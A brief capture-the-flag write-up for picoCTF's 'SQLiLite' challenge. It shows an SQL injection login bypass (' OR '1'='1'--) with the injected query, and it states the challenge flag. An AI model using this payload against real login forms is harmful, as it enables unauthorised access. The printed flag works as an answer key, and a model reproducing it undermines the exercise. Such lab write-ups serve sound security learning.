# SQLiLite — picoCTF

**Category:** Web
**Difficulty:** Medium
**Flag:** `picoCTF{L00k5_l1k3_y0u_solv3d_it_ec8a64c7}`

---

login page. no registration

first test of the login page, it shows literally the username, password, and sql statement

```
username: admin
password: admin
SQL query: SELECT * FROM users WHERE name='admin' AND password='admin'
```

given the statement given and challenge name, it is most definitely an unsanitized sqlite input

```
username: ' OR '1'='1'--
password: admin
SQL query: SELECT * FROM users WHERE name='' OR '1'='1'--' AND password='admin'
```

site says flag is in plain sight but its not visible. inspected the page and the flag is under a hidden element.

![](../screenshots/1.png)

flag captured :>

```
picoCTF{L00k5_l1k3_y0u_solv3d_it_ec8a64c7}
```
